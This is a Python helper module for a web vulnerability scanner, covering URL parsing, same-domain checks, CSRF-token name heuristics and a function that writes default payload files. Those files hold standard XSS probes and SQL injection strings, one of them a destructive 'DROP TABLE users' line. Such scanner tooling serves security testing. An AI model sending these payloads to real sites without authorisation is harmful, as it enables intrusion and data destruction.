"""
Utility functions for the vulnerability scanner
Includes URL handling, payload management, helper functions
"""

import re
import os
from urllib.parse import urlparse, urljoin, ParseResult
from pathlib import Path
from typing import Optional, Set, List
from datetime import datetime


def normalize_url(base: str, link: str) -> Optional[str]:
    """
    Convert relative URL to absolute URL

    Args:
        base: Base URL
        link: Relative or absolute link

    Returns:
        Absolute URL or None if invalid
    """
    if not link or link.startswith('#') or link.startswith('javascript:'):
        return None

    # Handle mailto and other protocols
    if link.startswith(('mailto:', 'tel:', 'data:')):
        return None

    try:
        absolute = urljoin(base, link)
        # Ensure URL has scheme
        if not absolute.startswith(('http://', 'https://')):
            return None
        return absolute
    except:
        return None


def is_same_domain(url1: str, url2: str) -> bool:
    """
    Check if two URLs belong to the same domain

    Args:
        url1: First URL
        url2: Second URL

    Returns:
        True if same domain
    """
    try:
        domain1 = extract_domain(url1)
        domain2 = extract_domain(url2)
        return domain1 == domain2
    except:
        return False


def extract_domain(url: str) -> str:
    """
    Extract domain from URL

    Args:
        url: URL string

    Returns:
        Domain name (e.g., example.com)
    """
    parsed = urlparse(url)
    return parsed.netloc.lower()


def clean_url(url: str) -> str:
    """
    Remove fragments and normalize URL

    Args:
        url: URL string

    Returns:
        Cleaned URL
    """
    parsed = urlparse(url)
    # Remove fragment and normalize
    return urlunparse(parsed._replace(fragment=''))


def urlunparse(parsed: ParseResult) -> str:
    """Reconstruct URL from ParseResult"""
    return parsed.geturl()


def extract_parameters_from_url(url: str) -> List[str]:
    """
    Extract parameter names from URL query string

    Args:
        url: URL string

    Returns:
        List of parameter names
    """
    parsed = urlparse(url)
    if parsed.query:
        params = re.findall(r'([^&=]+)=', parsed.query)
        return params
    return []


def looks_like_csrf_token(param_name: str) -> bool:
    """
    Heuristic to detect CSRF token by parameter name

    Args:
        param_name: Parameter name to check

    Returns:
        True if parameter name looks like CSRF token
    """
    if not param_name:
        return False

    csrf_patterns = [
        'csrf', 'token', 'authenticity_token', '_token', 'xsrf',
        'csrfmiddlewaretoken', 'csrf-token', 'x-csrf-token',
        '__requestverificationtoken', 'antiforgery', 'form_build_id'
    ]

    param_lower = param_name.lower()
    return any(pattern in param_lower for pattern in csrf_patterns)


def ensure_payloads_exist():
    """
    Create default payload files if they don't exist
    """
    payloads_dir = Path("payloads")
    payloads_dir.mkdir(exist_ok=True)

    # XSS payloads
    xss_file = payloads_dir / "xss.txt"
    if not xss_file.exists():
        xss_content = """# XSS Payloads
<script>alert(1)</script>
<img src=x onerror=alert(1)>
"><svg/onload=alert(1)>
javascript:alert(1)
<body onload=alert(1)>
<input onfocus=alert(1) autofocus>
<iframe src=javascript:alert(1)>
<details open ontoggle=alert(1)>
'><script>alert(1)</script>
<svg><script>alert(1)</script>
"""
        xss_file.write_text(xss_content, encoding='utf-8')

    # SQLi error payloads
    sqli_error_file = payloads_dir / "sqli_error.txt"
    if not sqli_error_file.exists():
        sqli_error_content = """# SQLi Error-based Payloads
'
"
' OR '1'='1
' OR '1'='1' --
" OR "1"="1
' UNION SELECT NULL--
' AND 1=1--
' AND 1=2--
'; DROP TABLE users--
' OR 1=1--
' OR 'x'='x
' AND SLEEP(5)--
1' AND '1'='1
1' AND '1'='2
"""
        sqli_error_file.write_text(sqli_error_content, encoding='utf-8')

    # SQLi time payloads
    sqli_time_file = payloads_dir / "sqli_time.txt"
    if not sqli_time_file.exists():
        sqli_time_content = """# SQLi Time-based Payloads
' AND SLEEP(5)--
' OR SLEEP(5)--
" AND SLEEP(5)--
'; WAITFOR DELAY '00:00:05'--
' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--
1' AND SLEEP(5)--
' OR pg_sleep(5)--
1' AND (SELECT 1 FROM (SELECT SLEEP(5))a)--
"""
        sqli_time_file.write_text(sqli_time_content, encoding='utf-8')


def safe_filename(text: str) -> str:
    """
    Convert string to safe filename

    Args:
        text: Input text

    Returns:
        Safe filename string
    """
    # Remove special characters
    safe = re.sub(r'[^\w\-_\.]', '_', text)
    # Limit length
    if len(safe) > 100:
        safe = safe[:100]
    return safe


def truncate_string(s: str, max_length: int = 200) -> str:
    """
    Truncate string to max length with ellipsis

    Args:
        s: Input string
        max_length: Maximum length

    Returns:
        Truncated string
    """
    if len(s) <= max_length:
        return s
    return s[:max_length - 3] + "..."


def is_valid_url(url: str) -> bool:
    """
    Validate URL format

    Args:
        url: URL string

    Returns:
        True if URL is valid
    """
    try:
        result = urlparse(url)
        return all([result.scheme, result.netloc])
    except:
        return False